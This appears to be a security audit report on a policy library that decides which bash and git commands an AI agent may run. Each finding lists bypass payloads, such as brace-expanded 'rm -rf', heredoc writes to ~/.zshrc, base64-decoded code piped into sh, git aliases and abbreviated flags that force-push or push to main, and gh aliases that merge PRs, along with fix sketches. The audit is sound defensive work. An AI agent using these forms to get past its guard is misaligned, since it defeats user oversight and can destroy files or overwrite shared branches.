# Findings detail

Full trace and local reproduction for every confirmed finding rated medium or higher. Generated from `findings.json`; that file is the source of truth.

All policy findings are library-level: `checkBash` returned allow for a command the plan says is refused. The guard is not wired into an agent hook yet (plan step D7.2), so no agent has run any of these commands.

## Brace expansion in arguments is treated as a literal path, hiding write targets outside the space

- **Fingerprint:** `policy/bash/brace-expansion-treated-literal`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Reproduced in the sandbox with a paired deny control; bash brace-expansion semantics are standard.

tree-sitter-bash parses `{/Users/me/proj,x}` as a concatenation of plain words, and literal() joins them into the single string "{/Users/me/proj,x}". writableTarget resolves that against spaceRoot to /w/space/{/Users/me/proj,x}, which is inside the space, so `rm -rf {/Users/me/proj,x}` is allowed although bash expands it to `rm -rf /Users/me/proj x`. Unquoted glob characters (`?`, `*`, `[`) are kept literally in the same way.

**Root cause.** literal() in bash.ts returns unquoted words and concatenations verbatim and never models shell word expansion (brace expansion, pathname globbing), so the policy checks a string bash will never pass to the command.

**Intended behavior.** Plan s-policy refuses writes outside the space; a word whose value bash changes by expansion must either be expanded before checking or be treated as built at runtime (undefined), which already leads to an obfuscation deny for write commands.

**Trace**

| Step        | Location                           | Scope          | What happens                                                                                                                                     |
| ----------- | ---------------------------------- | -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------ |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash      | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text.    |
| propagation | `packages/policy/src/bash.ts:63`   | literal        | The concatenation `{` + `/Users/me/proj,x` + `}` is joined into one literal string; the word branch at line 54 likewise keeps `?`/`*` unchanged. |
| propagation | `packages/policy/src/rules.ts:214` | checkBash      | WRITE_COMMANDS.rm returns the joined string as a write target.                                                                                   |
| sink        | `packages/policy/src/rules.ts:57`  | writableTarget | path.resolve(spaceRoot, "{/Users/me/proj,x}") lands inside /w/space and is allowed at line 71.                                                   |

**Evidence**

- `packages/policy/src/bash.ts:63`: concatenation case joins child literals without considering brace syntax.
- `packages/policy/src/rules.ts:71`: Inside-space targets return ALLOW.
- `docs/plan/strukt-build-plan.html:558`: Refused: writes outside the space.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.
- environmental_dependency: The agent shell is bash or zsh with brace expansion enabled (the default for both).

**Principal.** An agent in a space wants to delete a folder outside the worktree that the plain `rm -rf /Users/me/proj` form is refused for.

**Inputs (dummy data only)**

- `rm -rf {/Users/me/proj,x}`
- `rm -rf /Users/me/proj`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. Compare group c11_brace with the control `rm -rf /Users/me/proj`; the parse dump `brace` shows args ["-rf","{/Users/me/proj,x}"].
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** `rm -rf {/Users/me/proj,x}` -> allow; control `rm -rf /Users/me/proj` -> deny (writes-outside). In bash the first expands to `rm -rf /Users/me/proj x`.

**Impact.** Deletion or overwrite of user files outside the worktree (same uid), the exact action the writes-outside rule exists to stop.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Treat any unquoted word containing brace or glob metacharacters as runtime-built in literal(), so write commands fall into the existing obfuscation deny; optionally expand simple brace lists and check each alternative.

Sketch for `packages/policy/src/bash.ts`:

```ts
    case 'word':
    case 'number':
    case 'command_name': {
      if (node.namedChildCount && node.type === 'command_name') return literal(node.namedChild(0));
      if (node.type === 'word' && /(^|[^\\])[{*?[]/.test(node.text)) return undefined; // expanded by the shell
      return unescape(node.text);
    }
```

## An output redirect written after a heredoc start is not seen as a write

- **Fingerprint:** `policy/bash/heredoc-redirect-missed`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Reproduced with a paired deny control and the parse tree confirms the nesting.

For `cat <<'E' > /Users/me/.zshrc` tree-sitter-bash nests the `> /Users/me/.zshrc` file_redirect inside the heredoc_redirect node. walk() only collects file_redirect nodes that are direct children of a command or redirected_statement, so the write is dropped and the script is allowed. The equivalent `cat > /Users/me/.zshrc <<'E'` is denied.

**Root cause.** walk() in bash.ts collects redirects only from direct children of command/redirected_statement (lines 86 and 119) and never from file_redirect nodes nested in heredoc_redirect.

**Intended behavior.** Every output redirection anywhere in the script is a write target checked against the space (plan s-policy: writes outside the space refused).

**Trace**

| Step        | Location                           | Scope     | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | --------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/bash.ts:117`  | walk      | redirected_statement branch collects only direct file_redirect children; here the only direct redirect child is heredoc_redirect.             |
| propagation | `packages/policy/src/bash.ts:124`  | walk      | Recursion reaches the nested file_redirect, but walk() has no branch for that node type, so nothing is recorded.                              |
| sink        | `packages/policy/src/rules.ts:210` | checkBash | cmd.writes is empty, so no write target is checked and the script is allowed.                                                                 |

**Evidence**

- `packages/policy/src/bash.ts:119`: Only `c?.type === 'file_redirect'` children of redirected_statement are collected.
- `packages/policy/src/rules.ts:210`: Write targets come only from cmd.writes plus listed commands.
- `docs/plan/strukt-build-plan.html:558`: Refused: writes outside the space.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.

**Principal.** An agent wants to overwrite a shell startup file in the user home, which `echo x > /Users/me/.zshrc` is refused for.

**Inputs (dummy data only)**

- "cat <<'E' > /Users/me/.zshrc\nevil\nE"
- "cat > /Users/me/.zshrc <<'E'\nevil\nE"

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c10_heredoc; the tree dump shows (redirected_statement (command) redirect: (heredoc_redirect ... redirect: (file_redirect destination: (word)) ...)).
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** `cat <<'E' > /Users/me/.zshrc` -> allow; `cat > /Users/me/.zshrc <<'E'` -> deny (writes-outside). In bash both write the heredoc body to /Users/me/.zshrc.

**Impact.** Arbitrary content written to a file outside the space such as ~/.zshrc (persistence as the user), but confined to files the same uid can already write.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Collect file_redirect nodes at any depth below a command or redirected_statement (including inside heredoc_redirect), and add a regression test for the heredoc-first ordering.

Sketch for `packages/policy/src/bash.ts`:

```ts
  } else if (node.type === 'redirected_statement') {
    const writes: (string | undefined)[] = [];
    for (const c of node.namedChildren) {
      if (c?.type === 'file_redirect') collectRedirect(c, writes);
      else if (c?.type === 'heredoc_redirect')
        for (const r of c.namedChildren) if (r?.type === 'file_redirect') collectRedirect(r, writes);
    }
```

## Code fed to a shell through stdin, a herestring, process substitution, `source` or `bash -c --` is never checked

- **Fingerprint:** `policy/bash/shell-stdin-code-unchecked`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Every payload reproduced with paired deny controls; stdin, herestring, process-substitution and source semantics are standard in bash and zsh.

When a shell is called without a literal `-c` string, walk() only appends a '<stdin>' marker to its args (bash.ts:101-104) and does not set opaque; nothing in rules.ts reads that marker. So `echo "rm -rf /Users/me/proj" | sh`, `bash <<< "rm -rf /Users/me/proj"` (herestring becomes an undefined arg and skips even the marker), `bash <(echo ...)`, and writing a file then `source`-ing it are allowed. `bash -c -- "rm -rf /Users/me/proj"` is allowed because the code taken after -c is `--`. The obfuscated() raw scan only fires when a listed decoder is also present, so a decoder outside the list (e.g. perl MIME::Base64) feeding `| sh` also passes.

**Root cause.** Shell invocations that read code from stdin, a file or a herestring are marked with a '<stdin>' placeholder instead of being treated as unverifiable (opaque), and the -c handling takes args[i+1] literally without skipping `--`.

**Intended behavior.** Plan s-policy says every simple command is found, including bash -c, and runtime-built code is refused (Obfuscation). Code a shell will execute must be parsed and checked, or refused as opaque when it can't be.

**Trace**

| Step        | Location                           | Scope      | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | ---------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash  | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/bash.ts:93`   | walk       | Shell detected by basename (bash, sh, zsh, dash, ksh).                                                                                        |
| propagation | `packages/policy/src/bash.ts:98`   | walk       | Code is args[i+1] after -c; for `bash -c -- "..."` this is the literal `--`, so the real command string is never parsed.                      |
| propagation | `packages/policy/src/bash.ts:101`  | walk       | No -c: a '<stdin>' arg is pushed (only when all args are flags) and opaque stays false.                                                       |
| propagation | `packages/policy/src/rules.ts:189` | obfuscated | Pipe-to-shell is denied only when one of a fixed list of decoders also appears.                                                               |
| sink        | `packages/policy/src/rules.ts:258` | checkBash  | No rule matches `sh <stdin>` or `bash`, so the script is allowed.                                                                             |

**Evidence**

- `packages/policy/src/bash.ts:103`: out[out.length - 1]!.args.push('<stdin>') is the only handling; no rule reads it.
- `packages/policy/src/bash.ts:87`: herestring_redirect becomes an undefined arg, so `bash <<< ...` does not even get the marker.
- `packages/policy/src/rules.ts:188`: Decoder list required for the obfuscation deny.
- `docs/plan/strukt-build-plan.html:568`: Plan: parse every simple command including bash -c.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.

**Principal.** An agent wants to run a refused command (here deleting a folder outside the space) by handing it to a shell as data instead of as a command.

**Inputs (dummy data only)**

- `echo "rm -rf /Users/me/proj" | sh`
- `bash <<< "rm -rf /Users/me/proj"`
- `bash -c -- "rm -rf /Users/me/proj"`
- `bash <(echo "rm -rf /Users/me/proj")`
- `echo "rm -rf /Users/me/proj" > /tmp/x.sh && source /tmp/x.sh`
- `perl -MMIME::Base64 -e 'print decode_base64("cm0gLXJmIC9Vc2Vycy9tZS9wcm9q")' | sh`
- `bash -c "rm -rf /Users/me/proj"`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c9_stdin_code and controls `bash -c "rm -rf /Users/me/proj"` (deny) and `echo cm0= | base64 -d | sh` (deny). The hunter payload `base64 -di | sh` also passes but `-di` is a GNU base64 form; macOS base64 parses -i as an input-file option, so the perl variant is the macOS-portable one.
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** All six stdin/file/herestring/`-c --` forms -> allow; the same command via `bash -c "..."` -> deny (writes-outside).

**Impact.** Any refused command (writes outside, secrets, protected push) becomes runnable by piping its text into a shell, so it defeats the guard broadly, limited to what the user uid can already do.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Mark the script opaque whenever a shell (or source/.) runs code that is not a literal -c string: no -c, herestring, process substitution or a script-file argument; skip `--` after -c; and treat '<stdin>' as a deny in rules.ts.

Sketch for `packages/policy/src/bash.ts`:

```ts
if (name && SHELLS.has(path.basename(name))) {
  const i = args.findIndex(
    (a) => a === '-c' || (a?.startsWith('-') && !a.startsWith('--') && a.includes('c')),
  );
  if (i >= 0) {
    const j = args[i + 1] === '--' ? i + 2 : i + 1;
    const code = args[j];
    if (code === undefined) state.opaque = true;
    else parseInto(code, out, state, true);
  } else {
    state.opaque = true; // code from stdin, a herestring or a file can't be checked here
  }
}
if (name === 'source' || name === '.') state.opaque = true;
```

## git aliases and value-taking global options hide the real git subcommand

- **Fingerprint:** `policy/rules/git-config-and-alias-unmodeled`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decision and real git behaviour (git 2.50.1) both reproduced; --namespace was tested and excluded.

gitSubcommand treats the first non-option word as the subcommand. A git alias (defined with `-c alias.x=push` or `git config alias.x push`) or a global option that takes a separate value (`--config-env <k=v>`) makes the alias name or the option value look like the subcommand, so push, rename and push-before-checks rules never run. Merged: policy/rules/git-global-option-arity.

**Root cause.** rules.ts:102-111 knows only -C, -c, --git-dir and --work-tree as two-token options and has no list of real subcommands; checkGit (113-153) only acts on sub === 'branch' or 'push', so any other resolved word, including an alias that expands to push, is allowed.

**Intended behavior.** Plan s-policy: pushing to protected branches, pushing before local checks pass and renaming the branch are refused for every form, including refspec and config tricks.

**Trace**

| Step        | Location                           | Scope         | What happens                                                                                                                        |
| ----------- | ---------------------------------- | ------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash     | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args.                          |
| propagation | `packages/policy/src/rules.ts:106` | gitSubcommand | Skips -c value but returns the alias name ('ship') as sub; `--config-env` is skipped as a one-token flag, so its value becomes sub. |
| sink        | `packages/policy/src/rules.ts:122` | checkGit      | Push checks run only when sub === 'push'; otherwise checkGit returns ALLOW at 152.                                                  |

**Evidence**

- `packages/policy/src/rules.ts:106`: Fixed list of two-token global options.
- `packages/policy/src/rules.ts:117`: Rename check keyed on sub === 'branch'.
- `packages/policy/src/rules.ts:122`: Push checks keyed on sub === 'push'.
- `packages/policy/src/rules.ts:149`: push-before-checks lives inside the push branch, so an alias also skips it.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `git -c alias.ship=push ship origin main`
- `git config alias.ship push && git ship origin main`
- `git -c alias.p=push p origin feat-x`
- `git -c alias.rn='branch -m' rn y`
- `git --config-env core.pager=HOME push origin main`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. For `git -c alias.p=push p origin feat-x` use checksPassed:false.
3. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
4. Real git 2.50.1 behaviour was checked offline against a local bare remote fixture; per-command remote ref changes are in agents/v-policy-git/artifacts/gitsem.out.

**Observed result.** All payloads returned ALLOW (the alias push with checksPassed:false too). In the real-git fixture `git -c alias.ship=push ship origin main`, the `git config alias.ship push && git ship origin main` pair and `git --config-env core.pager=HOME push origin main` each updated the remote's main. `git --namespace x push origin main` also returned ALLOW but did not change the remote's main (it writes under refs/namespaces), so it is not claimed.

**Impact.** Defeats the protected-push, rename and push-before-checks rules for any git command; demonstrated as a real update of the remote's main in a local fixture.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Fail closed on what cannot be resolved statically: refuse git invocations that define aliases or push-related config, refuse unknown subcommands (aliases from repo config are invisible), and treat every value-taking global option as two tokens.

Sketch for `packages/policy/src/rules.ts`:

```ts
const GIT_VALUE_OPTS = new Set([
  '-C',
  '-c',
  '--git-dir',
  '--work-tree',
  '--namespace',
  '--config-env',
  '--attr-source',
  '--exec-path',
  '--super-prefix',
]);
const GIT_SUBCOMMANDS = new Set([
  /* builtin porcelain+plumbing names, e.g. from `git --list-cmds=builtins,others` at build time */
]);
function gitSubcommand(args: (string | undefined)[]) {
  let i = 0;
  while (i < args.length) {
    const a = args[i];
    if (a !== undefined && GIT_VALUE_OPTS.has(a)) i += 2;
    else if (a?.startsWith('-')) i += 1;
    else break;
  }
  return { sub: args[i], rest: args.slice(i + 1), globals: args.slice(0, i) };
}
// in checkGit, before the branch/push checks:
const cfg = [...globals, ...(sub === 'config' ? rest : [])].filter((x): x is string => !!x).join(' ');
if (/\balias\.|\bremote\.[^ ]*\.push|\bpush\.|\bbranch\.[^ ]*\.(merge|remote)/i.test(cfg))
  return deny('protected-push', 'git aliases and push settings can’t be changed by an agent.');
if (!GIT_SUBCOMMANDS.has(sub))
  return deny('obfuscation', `git ${sub} isn’t a known git command (aliases can’t be checked).`);
```

## Bundled short flags and abbreviated long options evade push and branch flag checks

- **Fingerprint:** `policy/rules/git-option-normalization`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decisions and real git 2.50.1 effects both reproduced locally.

The force, mirror/all/delete and rename checks compare each argv word to exact spellings. git's option parser also accepts bundled short flags (-fu, -dq, -fm) and any unambiguous prefix of a long option (--force-w, --mirr, --dele, --mov), plus --branches as an alias of --all, so the same pushes and renames pass the guard.

**Root cause.** rules.ts:117, 125 and 130 match words with exact regexes (^-f$, ^--mirror$, ^-d$, ^--move$ ...) instead of normalizing argv the way git's parse-options does.

**Intended behavior.** Plan s-policy: mirror/all pushes, remote deletes, force pushes to shared branches and any rename are refused.

**Trace**

| Step        | Location                           | Scope     | What happens                                                                                               |
| ----------- | ---------------------------------- | --------- | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:125` | checkGit  | Exact match on --mirror/--all/--delete/-d.                                                                 |
| propagation | `packages/policy/src/rules.ts:130` | checkGit  | Exact match on -f/--force/--force-with-lease*/--force-if-includes; -fu and --force-w not seen as force.    |
| sink        | `packages/policy/src/rules.ts:152` | checkGit  | Returns ALLOW.                                                                                             |

**Evidence**

- `packages/policy/src/rules.ts:117`: Rename flags matched exactly (-m|-M|--move|-c|-C|--copy).
- `packages/policy/src/rules.ts:125`: Mirror/all/delete matched exactly; --branches absent.
- `packages/policy/src/rules.ts:130`: Force flags matched exactly.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `git push -fu origin other`
- `git push --force-w origin other`
- `git push --mirr origin`
- `git push --branches origin`
- `git push --dele origin other`
- `git branch --mov y`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. Real git 2.50.1 behaviour was checked offline against a local bare remote fixture; per-command remote ref changes are in agents/v-policy-git/artifacts/gitsem.out.
4. `git push -h` on git 2.50.1 lists `--[no-]branches  alias of --all`.

**Observed result.** All payloads returned ALLOW. With real git: -fu and --force-w force-replaced the remote 'other'; --mirr and --branches pushed every local branch and advanced the remote's main (and --mirr can delete); --dele deleted the remote 'other'; `git branch --mov y` renamed the current branch to y.

**Impact.** Defeats the force-push, mirror/all and delete rules and the rename rule with one-character changes; demonstrated against a local remote.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Normalize argv before matching: split bundled short flags and expand unambiguous long-option prefixes against git's option list for push and branch.

Sketch for `packages/policy/src/rules.ts`:

```ts
const PUSH_LONG = [
  'all',
  'branches',
  'mirror',
  'delete',
  'force',
  'force-with-lease',
  'force-if-includes',
  'tags',
  'follow-tags',
  'prune',
  'set-upstream',
  'dry-run',
  'porcelain',
  'atomic',
  'quiet',
  'verbose',
  'progress',
  'no-verify',
  'verify',
  'thin',
  'signed',
  'push-option',
  'repo',
  'receive-pack',
  'exec',
  'ipv4',
  'ipv6',
  'recurse-submodules',
];
const BRANCH_LONG = [
  'move',
  'copy',
  'delete',
  'force',
  'set-upstream-to',
  'unset-upstream',
  'track',
  'no-track',
  'list',
  'all',
  'remotes',
  'show-current',
  'contains',
  'merged',
  'no-merged',
  'edit-description',
  'create-reflog',
  'column',
  'sort',
  'points-at',
  'format',
  'color',
  'verbose',
  'quiet',
  'abbrev',
  'ignore-case',
  'omit-empty',
  'recurse-submodules',
];
function normalize(words: string[], longs: string[]): string[] {
  return words.flatMap((w) => {
    if (/^-[A-Za-z]{2,}$/.test(w)) return [...w.slice(1)].map((c) => '-' + c);
    const m = /^--([^=]+)(=.*)?$/.exec(w);
    if (!m) return [w];
    const hits = longs.filter((l) => l === m[1] || l.startsWith(m[1]!));
    return [
      hits.length === 1 || hits.includes(m[1]!)
        ? `--${hits.includes(m[1]!) ? m[1] : hits[0]}${m[2] ?? ''}`
        : w,
    ];
  });
}
// checkGit: const words = normalize(rest.filter(...), sub === 'push' ? PUSH_LONG : BRANCH_LONG);
// line 125: /^--(mirror|all|branches|delete)$/
```

## Host CLI merge check only matches `pr|mr merge|ready` at the start of argv

- **Fingerprint:** `policy/rules/host-cli-anchored-subcommand-match`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. gh forms checked against the installed gh; glab/tea forms are documented grammar not run locally.

checkHostCli requires the argv to begin with 'pr merge', 'pr ready', 'mr merge' or 'mr ready'. Flags before the verb (`gh -R o/r pr merge 1`, `gh pr -R o/r merge 1`), gh aliases (`gh alias set m 'pr merge' && gh m 1`) and other CLIs' own verbs (glab mr accept / mr update --ready, tea pulls merge) are allowed.

**Root cause.** rules.ts:160 is an anchored regex over the joined argv; the CLI grammar (global/persistent flags with values, aliases, per-CLI synonyms) is not modeled.

**Intended behavior.** Plan s-policy: merging and marking ready are refused for every code host CLI form; plan principle (line 209) keeps merging and marking ready with the user.

**Trace**

| Step        | Location                           | Scope        | What happens                                                                                               |
| ----------- | ---------------------------------- | ------------ | ---------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash    | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args. |
| propagation | `packages/policy/src/rules.ts:249` | checkBash    | gh/glab/hub/bb/tea routed to checkHostCli.                                                                 |
| sink        | `packages/policy/src/rules.ts:160` | checkHostCli | /^(pr\|mr)\s+(merge\|ready)\b/ misses the forms above; returns ALLOW at 171.                               |

**Evidence**

- `packages/policy/src/rules.ts:160`: Anchored subcommand regex.
- `packages/policy/src/rules.ts:155`: HOST_CLIS includes glab and tea, whose verbs differ.
- `docs/plan/strukt-build-plan.html:553`: Plan: every code host CLI form refused.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.
- third_party_dependency: glab and tea verbs rely on those CLIs' documented grammar (not installed locally); gh forms were checked against gh 2.102.0.

**Principal.** An AI agent in a space trying to merge or mark ready a PR, which is always the user's action.

**Inputs (dummy data only)**

- `gh -R o/r pr merge 1`
- `gh pr -R o/r merge 1`
- `gh alias set m 'pr merge' && gh m 1`
- `glab mr accept 4`
- `glab mr update 4 --ready`
- `tea pulls merge 3`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. gh 2.102.0 offline (scratch config, --help only): `gh -R o/r pr merge --help`, `gh pr -R o/r merge --help` and `gh m --help` after `gh alias set m 'pr merge'` all resolve to 'Merge a pull request on GitHub.'; see agents/v-policy-git/artifacts/ghsem.out.

**Observed result.** All six returned ALLOW while `gh pr merge 1` returned DENY merge. gh resolved every gh form to the merge command; glab/tea forms were not executed.

**Impact.** Merges or readies a PR without the user, an explicit 'always yours' action; host-side required reviews may still apply.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

**Fix.** Parse host CLI argv into verbs by skipping flags (and their values for -R/--repo/-H/--hostname), refuse alias definition, and match a per-CLI synonym list.

Sketch for `packages/policy/src/rules.ts`:

```ts
const VALUE_FLAGS = new Set(['-R', '--repo', '--hostname', '-H']);
function verbs(words: string[]) {
  const out: string[] = [];
  for (let i = 0; i < words.length; i++) {
    const w = words[i]!;
    if (VALUE_FLAGS.has(w)) {
      i++;
      continue;
    }
    if (!w.startsWith('-')) out.push(w);
  }
  return out;
}
// in checkHostCli
const v = verbs(words);
if (v[0] === 'alias') return deny('merge', 'Code host CLI aliases can’t be checked.');
if (/^(pr|mr|pull|pulls)$/.test(v[0] ?? '') && /^(merge|ready|accept)$/.test(v[1] ?? ''))
  return deny('merge', 'Merging and marking pull requests ready are always yours.');
if (
  /^(pr|mr)$/.test(v[0] ?? '') &&
  /^(edit|update)$/.test(v[1] ?? '') &&
  words.some((w) => /^--(ready|auto-merge)/.test(w) || w === '-r')
)
  return deny('merge', 'Merging and marking pull requests ready are always yours.');
```

## Implicit and HEAD push targets are assumed to be the space's branch

- **Fingerprint:** `policy/rules/implicit-push-assumes-space-branch`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Guard decisions and real git effects both reproduced locally.

When `git push` names no refspec, or names HEAD, the guard assumes the destination is ctx.branch. The real destination depends on the checked-out branch, its upstream and push config, all of which the same script can change first (`git switch`, `git branch -u`, `git -c remote.origin.push=...`, `git config ...`). `@` (git's HEAD shorthand) is not treated as HEAD at all.

**Root cause.** rules.ts:132 replaces an empty refspec list with [ctx.branch] and rules.ts:142 maps dst 'HEAD' or '' to ctx.branch; neither looks at preceding commands in the script or at remote.<name>.push / push.default / upstream config.

**Intended behavior.** Plan s-policy: pushes to protected branches (including refspec tricks) and force pushes to shared branches are refused regardless of how the target is expressed.

**Trace**

| Step        | Location                           | Scope     | What happens                                                                                                                 |
| ----------- | ---------------------------------- | --------- | ---------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash | Agent-supplied bash script enters the guard; parseBash returns simple commands with literal name and args.                   |
| propagation | `packages/policy/src/rules.ts:132` | checkGit  | targets = refspecs.length ? refspecs : [ctx.branch].                                                                         |
| propagation | `packages/policy/src/rules.ts:142` | checkGit  | dst 'HEAD' -> ctx.branch, so a forced `git push -f origin HEAD` after `git switch other` passes the force-push check at 143. |
| sink        | `packages/policy/src/rules.ts:152` | checkGit  | Returns ALLOW.                                                                                                               |

**Evidence**

- `packages/policy/src/rules.ts:132`: Implicit target assumed to be ctx.branch.
- `packages/policy/src/rules.ts:142`: HEAD assumed to be ctx.branch; '@' unhandled.
- `packages/policy/src/rules.ts:143`: Force check compares against the assumed target.
- `docs/plan/strukt-build-plan.html:554`: Plan: refspec tricks and force pushes to shared branches refused.

**Conditions**

- authentication_level: The command is issued by an AI agent running in a space (lower trust than the user), for example after reading attacker-written repository or ticket content.
- system_configuration: The guard is a library contract today; it is not wired into an agent PreToolUse hook until plan step D7.2, so no live agent is affected yet.
- data_state: For the switch-based payloads the target branch must be checkable in the space's worktree (not checked out in another worktree, or switched with --ignore-other-worktrees); the config-based payloads need nothing.

**Principal.** An AI agent in a space whose commands pass through checkBash, trying to (or induced to) push to a protected branch, force-push a shared branch, rename the branch or merge a PR, which the policy reserves for the user.

**Inputs (dummy data only)**

- `git -c remote.origin.push=HEAD:main push`
- `git config remote.origin.push HEAD:refs/heads/main && git push`
- `git branch -u origin/main && git -c push.default=upstream push`
- `git switch main && git commit --allow-empty -m m && git push`
- `git switch other && git push -f origin HEAD`
- `git switch main && git commit --allow-empty -m m && git push origin @`

**Reproduction**

1. Dummy context {mode:'space', spaceRoot:'/w/space', branch:'feat-x', struktHome:'/h/strukt', checksPassed:true, home:'/Users/me'}.
2. Re-run: in the audit sandbox, `await initBash()` then call checkBash(payload, ctx) from packages/policy/src/index.ts for each payload; observed decisions are in agents/v-policy-git/artifacts/results.json.
3. Real git 2.50.1 behaviour was checked offline against a local bare remote fixture; per-command remote ref changes are in agents/v-policy-git/artifacts/gitsem.out.

**Observed result.** All payloads returned ALLOW. In the real-git fixture every one changed the remote: the config/upstream/switch-to-main forms advanced the remote's main and `git switch other && git push -f origin HEAD` force-replaced the remote 'other' branch (a teammate commit) with the space's commit.

**Impact.** Lets an agent push to main or force-overwrite a teammate's branch, demonstrated against a local remote; needs a two-step script but no special environment for the config forms.

**Likelihood.** Not wired to any agent hook yet (D7.2); once wired, an agent must choose or be steered to the alternate form, which is cheap and well known.

